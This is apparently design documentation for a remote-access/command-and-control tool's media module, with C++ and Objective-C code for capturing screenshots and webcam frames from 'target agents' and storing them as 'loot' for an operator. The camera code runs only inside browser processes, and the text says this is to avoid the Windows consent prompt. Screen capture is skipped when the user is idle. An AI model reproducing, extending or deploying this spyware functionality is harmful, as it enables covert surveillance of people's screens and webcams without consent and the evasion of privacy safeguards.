# Media Capture — Screenshot & Camera

## 1. Overview

Media capture provides on-demand screenshot and camera frame acquisition from target agents. Both features use the same request/response opcode pair (`SCREENSHOT_REQ` / `SCREENSHOT_RES`) distinguished by a subtype byte. The server UI displays results in the `MediaPanel` and supports saving captures to the `loot` database table.

### Protocol

| Opcode | Value | Direction | Payload |
|---|---|---|---|
| `SCREENSHOT_REQ` | `0x010C` | Server → Agent | `[subtype:1]` — `0`/`1` = screenshot, `2` = camera |
| `SCREENSHOT_RES` | `0x010D` | Agent → Server | `[status:2][w:4][h:4][jpeg_size:4][jpeg:jpeg_size]` |

### Agent Dispatch

```cpp
// client/src/Agent.cpp
if (opcode == SCREENSHOT_REQ) {
    const auto& raw = packet.getPayload();
    if (raw.empty() || raw[0] == 1) {
        handleScreenshot();
    } else if (raw[0] == 2) {
        handleCameraCapture();
    } else {
        handleScreenshot();
    }
}
```

### Agent Response Payload (both screenshot and camera)

```
Offset  Size  Description
0       2     Status (big-endian uint16): 0 = success, 1 = failure
2       4     Width (big-endian uint32)
6       4     Height (big-endian uint32)
10      4     JPEG data size (big-endian uint32)
14      N     JPEG bytes
```

---

## 2. Screenshot Capture

### 2.1 Cross-Platform Interface

```cpp
// client/include/ScreenCapture.hpp
struct CaptureResult {
    bool success = false;
    std::vector<uint8_t> jpeg_data;
    uint32_t width = 0;
    uint32_t height = 0;
    std::string error_msg;
};

CaptureResult captureScreen(uint32_t max_width = 1280,
                            uint32_t max_height = 720,
                            bool grayscale = false);

std::vector<uint8_t> encodeJpeg(const uint8_t* pixels,
                                int width, int height,
                                int quality = 85,
                                bool grayscale = false);
```

Parameters:
- `max_width` / `max_height`: The captured image is downscaled to fit within these bounds while preserving aspect ratio. Default: 1280×720.
- `grayscale`: If true, the JPEG is encoded in grayscale (smaller output). Ignored on macOS.
- `quality`: JPEG quality 1–100. Default: 85.

### 2.2 macOS — CoreGraphics (`client/src/ScreenCapture.mm`)

```cpp
CaptureResult captureScreen(uint32_t max_width, uint32_t max_height, bool) {
    // Resolve CGDisplayCreateImage at runtime (available on all macOS versions)
    static auto func = (CGImageRef(*)(CGDirectDisplayID))dlsym(
        RTLD_DEFAULT, "CGDisplayCreateImage");
    CGImageRef image = func(kCGDirectMainDisplay);

    // Downscale if needed via CGBitmapContext
    if (out_w != src_w || out_h != src_h) {
        CGContextRef ctx = CGBitmapContextCreate(
            nullptr, out_w, out_h, 8, out_w * 4, cs,
            kCGImageAlphaPremultipliedFirst);
        CGContextSetInterpolationQuality(ctx, kCGInterpolationHigh);
        CGContextDrawImage(ctx, CGRectMake(0, 0, out_w, out_h), image);
        finalImage = CGBitmapContextCreateImage(ctx);
    }

    // JPEG via NSBitmapImageRep
    NSBitmapImageRep* rep = [[NSBitmapImageRep alloc] initWithCGImage:finalImage];
    NSDictionary* props = @{ NSImageCompressionFactor: @0.85 };
    NSData* jpeg = [rep representationUsingType:NSBitmapImageFileTypeJPEG
                                     properties:props];
}
```

Key details:
- `CGDisplayCreateImage` is dynamically resolved via `dlsym` — it was obsoleted in macOS 15 but remains available at runtime on all versions.
- Captures from `kCGDirectMainDisplay` only (primary monitor).
- Downscaling uses `kCGInterpolationHigh` quality.
- JPEG encoding via `NSBitmapImageRep` with compression factor 0.85.

### 2.3 Windows — DXGI + GDI Fallback (`client/src/ScreenCapture.cpp`)

```cpp
CaptureResult captureScreen(uint32_t max_width, uint32_t max_height, bool grayscale) {
    // 1. Idle check — skip if user idle > 5 minutes
    GetLastInputInfo(&lastInput);
    if (GetTickCount() - lastInput.dwTime > 300000) {
        return error("user idle >5min, skipping capture");
    }

    // 2. Primary: DXGI Desktop Duplication
    bool ok = captureViaDxgi(pixels, out_w, out_h);

    // 3. Fallback: GDI BitBlt
    if (!ok) ok = captureViaBitBlt(pixels, out_w, out_h);

    // 4. Downscale if needed (nearest-neighbor)
    if (out_w > max_width || out_h > max_height) {
        float scale = std::min(max_width / out_w, max_height / out_h);
    }

    // 5. Encode JPEG via GDI+
    auto jpeg = encodeJpeg(final_pixels, out_w, out_h, 85, grayscale);
}
```

**DXGI path** (`captureViaDxgi`):
1. Dynamically loads `d3d11.dll` and `dxgi.dll`
2. Creates `ID3D11Device` + `IDXGIOutput1::DuplicateOutput`
3. `AcquireNextFrame` with 100ms timeout
4. Copies to staging texture with `D3D11_USAGE_STAGING + D3D11_CPU_ACCESS_READ`
5. Maps, copies row-by-row handling `RowPitch`

**GDI fallback** (`captureViaBitBlt`):
1. `GetSystemMetrics(SM_CXSCREEN)` / `SM_CYSCREEN`
2. `CreateCompatibleDC` + `CreateCompatibleBitmap`
3. `BitBlt` with `SRCCOPY`
4. `GetDIBits` with `BI_RGB` 32-bit, top-down orientation (negative height)

**JPEG encoding** (`encodeJpeg`):
1. Converts BGRA (4-byte) to RGB (3-byte); grayscale applies luminance: `g = 0.299R + 0.587G + 0.114B`
2. Uses `Gdiplus::Bitmap` + `Gdiplus::Image::Save` with `EncoderQuality`
3. Output via `CreateStreamOnHGlobal` → `IStream::Read`

### 2.4 Linux — Stub

```cpp
CaptureResult captureScreen(uint32_t, uint32_t, bool) {
    return {false, {}, 0, 0, "screenshot not supported on this platform"};
}
```

Not implemented. Returns an error.

### 2.5 Platform Summary

| Feature | Windows | macOS | Linux |
|---|---|---|---|
| Capture API | DXGI → BitBlt | CGDisplayCreateImage | Stub |
| JPEG encoding | GDI+ | NSBitmapImageRep | Stub |
| Downscale | Nearest-neighbor | CGBitmapContext | Stub |
| Idle guard | 5 min skip | None | None |
| Grayscale | Supported | Ignored | Stub |

---

## 3. Camera Capture

### 3.1 Cross-Platform Interface

```cpp
// client/include/CameraCapture.hpp
struct CameraResult {
    bool success = false;
    std::vector<uint8_t> jpeg_data;
    int width = 0;
    int height = 0;
    std::string error_msg;
};

CameraResult captureCamera(int width = 640, int height = 480);
void nv12ToBgra(const uint8_t* y_plane, const uint8_t* uv_plane,
                int width, int height, int y_pitch, int uv_pitch,
                std::vector<uint8_t>& bgra);
```

Parameters:
- `width` / `height`: Requested capture resolution. Default: 640×480.

### 3.2 Windows — MediaFoundation (`client/src/CameraCapture.cpp`)

```cpp
CameraResult captureCamera(int width, int height) {
    // 1. Only run inside known browser processes
    if (!isInsideBrowser()) {
        return {false, {}, 0, 0, "not in a browser process"};
    }

    // 2. Initialize MediaFoundation
    MFStartup(MF_VERSION, MFSTARTUP_NOSOCKET);

    // 3. Enumerate video capture devices
    MFCreateAttributes(&attrs, 1);
    attrs->SetGUID(MF_DEVSOURCE_ATTRIBUTE_SOURCE_TYPE,
                   MF_DEVSOURCE_ATTRIBUTE_SOURCE_TYPE_VIDCAP_GUID);
    MFEnumDeviceSources(attrs, &devices, &count);

    // 4. Activate first device → IMFMediaSource → IMFSourceReader
    devices[0]->ActivateObject(IID_PPV_ARGS(&mediaSource));
    MFCreateSourceReaderFromMediaSource(mediaSource, nullptr, &reader);

    // 5. Set output format to NV12 at requested resolution
    reader->SetCurrentMediaType(MF_SOURCE_READER_FIRST_VIDEO_STREAM,
                                nullptr, outputType);

    // 6. Read one frame
    reader->ReadSample(MF_SOURCE_READER_FIRST_VIDEO_STREAM,
                       0, nullptr, &flags, &timestamp, &sample);

    // 7. Extract NV12 data
    sample->GetBufferByIndex(0, &buffer);
    buffer->Lock(&data, nullptr, &maxLen);
    // Y plane: cam_w * cam_h bytes
    // UV plane: starts at y_pitch * cam_h

    // 8. Convert NV12 → BGRA
    nv12ToBgra(yPlane, uvPlane, cam_w, cam_h, yPitch, uvPitch, bgra);

    // 9. Encode BGRA → JPEG (reuses encodeJpeg from ScreenCapture)
    auto jpeg = encodeJpeg(bgra.data(), cam_w, cam_h, 85, false);
}
```

**Browser process detection:**

```cpp
bool isInsideBrowser() {
    wchar_t path[MAX_PATH];
    GetModuleFileNameW(nullptr, path, MAX_PATH);
    wchar_t* fname = wcsrchr(path, L'\\');
    _wcslwr(fname);

    const wchar_t* browsers[] = {
        L"chrome.exe", L"msedge.exe", L"firefox.exe",
        L"opera.exe", L"brave.exe", L"vivaldi.exe"
    };
    for (auto* b : browsers) {
        if (wcsstr(fname, b)) return true;
    }
    return false;
}
```

This guard prevents the Windows consent prompt from appearing when the agent is not running inside a browser (which typically already has camera permission).

**NV12 to BGRA conversion (`nv12ToBgra`):**

```cpp
void nv12ToBgra(const uint8_t* y_plane, const uint8_t* uv_plane,
                int width, int height, int y_pitch, int uv_pitch,
                std::vector<uint8_t>& bgra) {
    bgra.resize(width * height * 4);
    for (int y = 0; y < height; y++) {
        for (int x = 0; x < width; x++) {
            uint8_t Y = y_plane[y * y_pitch + x];
            uint8_t U = uv_plane[(y/2) * uv_pitch + (x/2) * 2];
            uint8_t V = uv_plane[(y/2) * uv_pitch + (x/2) * 2 + 1];
            // Rec.601:
            // R = Y + 1.402*(V-128), G = Y - 0.344*(U-128) - 0.714*(V-128)
            // B = Y + 1.772*(U-128)
            // Clamp to [0, 255]
            bgra[(y*width + x)*4 + 0] = B; // BGRA
            bgra[(y*width + x)*4 + 1] = G;
            bgra[(y*width + x)*4 + 2] = R;
            bgra[(y*width + x)*4 + 3] = 255; // Alpha
        }
    }
}
```

### 3.3 macOS & Linux — Not Supported

```cpp
// Agent.cpp handleCameraCapture() — non-Windows path:
std::vector<uint8_t> payload(14, 0);
payload[1] = 1;  // status = failure (big-endian 0x0001)
m_transport.sendPacket(SCREENSHOT_RES, std::string(payload.begin(), payload.end()));
```

Returns a 14-byte failure payload (status = 1, width/height/size = 0).

---

## 4. Server-Side Handling

### 4.1 Sending SCREENSHOT_REQ

```cpp
// server/src/network/server.cpp
void Server::sendScreenshotCommand(const QString& ip, uint8_t subtype) {
    std::string payload(1, static_cast<char>(subtype));
    sendToTcpClient(m_clients, ip, SCREENSHOT_REQ, payload);
    // Falls back to HTTP/2 if TCP fails
}
```

### 4.2 Parsing SCREENSHOT_RES

```cpp
if (opcode == SCREENSHOT_RES) {
    uint16_t status = (payload[0] << 8) | payload[1];
    int w = (payload[2] << 24) | (payload[3] << 16) |
            (payload[4] << 8)  | payload[5];
    int h = (payload[6] << 24) | (payload[7] << 16) |
            (payload[8] << 8)  | payload[9];
    uint32_t sz = (payload[10] << 24) | (payload[11] << 16) |
                  (payload[12] << 8)  | payload[13];
    QByteArray jpeg(reinterpret_cast<const char*>(&payload[14]), sz);
    emit screenshotReceived(ip, jpeg, w, h, status == 0);
}
```

### 4.3 MediaPanel UI (`server/src/ui/components/MediaPanel.cpp`)

The MediaPanel provides the operator interface:

```
┌─────────────────────────────────────┐
│ MEDIA CAPTURE                       │
│                                     │
│ [Select agent ▼]  [📷 Screenshot]   │
│                    [📷 Camera]      │
│                                     │
│  ┌─────────────────────────────┐    │
│  │                             │    │
│  │  (JPEG preview, scaled     │    │
│  │   to max 800×600)          │    │
│  │                             │    │
│  └─────────────────────────────┘    │
│                                     │
│  [Save to Loot]                     │
└─────────────────────────────────────┘
```

```cpp
void MediaPanel::displayScreenshot(const QString& ip, const QByteArray& jpeg,
                                    int width, int height, bool success) {
    QPixmap pixmap;
    if (pixmap.loadFromData(jpeg, "JPEG")) {
        QPixmap scaled = pixmap.scaled(800, 600, Qt::KeepAspectRatio,
                                        Qt::SmoothTransformation);
        m_previewLabel->setPixmap(scaled);
    }
    m_btnSave->setEnabled(true);
}
```

### 4.4 Save to Loot Database

```cpp
connect(m_mediaPanel, &MediaPanel::saveToLootRequested, this,
    [this](const QString& ip, const QByteArray& jpeg, int width, int height) {
        QString uuid = m_agentIpToUuid.value(ip);
        Inferno_Database::instance().logLoot(
            uuid, "screenshot.jpg", "image/jpeg", jpeg);
    });
```

Stored in the `loot` table as `BYTEA` (PostgreSQL) / `BLOB` (SQLite).

---

## 5. Agent-Side Building

### 5.1 Screenshot (`handleScreenshot`)

```cpp
void Agent::handleScreenshot() {
    auto result = captureScreen();
    std::vector<uint8_t> payload;
    // Big-endian: status(2) + width(4) + height(4) + jpeg_size(4) + jpeg(N)
    uint16_t status = result.success ? 0 : 1;
    payload.push_back((status >> 8) & 0xFF);
    payload.push_back(status & 0xFF);
    // ... width, height, size in big-endian ...
    payload.insert(payload.end(), result.jpeg_data.begin(), result.jpeg_data.end());
    m_transport.sendPacket(SCREENSHOT_RES, std::string(payload.begin(), payload.end()));
}
```

### 5.2 Camera (`handleCameraCapture`)

```cpp
void Agent::handleCameraCapture() {
#ifdef _WIN32
    auto result = captureCamera();
    // Same payload format as screenshot — reuses SCREENSHOT_RES opcode
    // payload: [status:2][w:4][h:4][jpeg_size:4][jpeg:N]
    m_transport.sendPacket(SCREENSHOT_RES, payload);
#else
    // Return 14-byte failure: status = 1, dimensions = 0, size = 0
    std::vector<uint8_t> payload(14, 0);
    payload[1] = 1; // big-endian status = 0x0001
    m_transport.sendPacket(SCREENSHOT_RES, std::string(payload.begin(), payload.end()));
#endif
}
```

---

## 6. Tests

### 6.1 macOS Capture Tests (`tests/macos_capture_test.mm`)

| Test | What it verifies |
|---|---|
| `test_cgimage_to_jpeg` | 8×8 synthetic red bitmap → JPEG via NSBitmapImageRep → non-empty → SOI marker `0xFF 0xD8` |
| `test_cgdisplay_create_image_resolved` | `dlsym(RTLD_DEFAULT, "CGDisplayCreateImage")` resolves at runtime |

### 6.2 Windows Screenshot Tests (`tests/screencapture_test.cpp`)

| Test | What it verifies |
|---|---|
| `test_encode_jpeg_rgb` | 2×2 BGRA pattern → `encodeJpeg` → non-empty → SOI marker |
| `test_encode_jpeg_grayscale_smaller` | 32×32 checkerboard → grayscale JPEG is smaller than color |
| `test_screenshot_packet_roundtrip` | SCREENSHOT_REQ and SCREENSHOT_RES serialize/deserialize correctly |

### 6.3 Windows Camera Tests (`tests/cameracapture_test.cpp`)

| Test | What it verifies |
|---|---|
| `test_nv12_to_bgra_gray` | NV12 all-gray → BGRA — alpha=255, RGB average ~128 |
| `test_nv12_to_bgra_red` | NV12 Rec.601 red → BGRA — R channel dominates |
| `test_camera_packet_roundtrip` | SCREENSHOT_REQ with subtype 2 round-trips |
| `test_camera_packet_subtype_screenshot` | SCREENSHOT_REQ with subtype 1 round-trips |

---

## 7. Platform Coverage

| Feature | Windows | macOS | Linux |
|---|---|---|---|
| Screenshot capture | ✅ DXGI + BitBlt | ✅ CGDisplayCreateImage | ❌ Stub |
| JPEG encoding | ✅ GDI+ | ✅ NSBitmapImageRep | ❌ Stub |
| Downscale | ✅ Nearest-neighbor | ✅ CGBitmapContext | ❌ |
| Idle guard | ✅ 5 min | ❌ | ❌ |
| Camera capture | ✅ MediaFoundation | ❌ | ❌ |
| NV12→BGRA | ✅ | N/A | N/A |
| Browser guard | ✅ | N/A | N/A |
| UI display | ✅ MediaPanel | ✅ MediaPanel | ✅ MediaPanel |
| Loot save | ✅ PostgreSQL | ✅ PostgreSQL | ✅ SQLite |
